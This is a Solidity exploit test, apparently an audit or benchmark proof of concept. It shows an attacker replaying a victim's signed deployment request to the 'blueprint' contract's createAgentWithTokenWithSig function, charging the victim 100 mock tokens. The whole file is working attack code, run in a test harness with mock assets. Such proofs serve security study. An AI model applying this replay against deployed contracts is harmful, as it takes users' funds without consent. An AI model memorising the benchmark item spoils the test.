// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_366_L09_r1 is ExhibitHarness {
    uint256 internal constant VICTIM_PK = 0xA11CE;
    address internal constant ATTACKER = address(0xB0B);

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configurePayment();

        mockToken.mint(victim, 1_000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes memory sig = _signDeploymentRequest(pid, proposal, serverURL);

        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(ATTACKER);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), serverURL, address(mockToken), sig
        );

        assertTrue(requestID != bytes32(0), "replay did not create request");
        assertEq(beforeBal - mockToken.balanceOf(victim), 100e18, "victim was not charged via replayed signature");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _signDeploymentRequest(bytes32 pid, string memory proposal, string memory serverURL)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
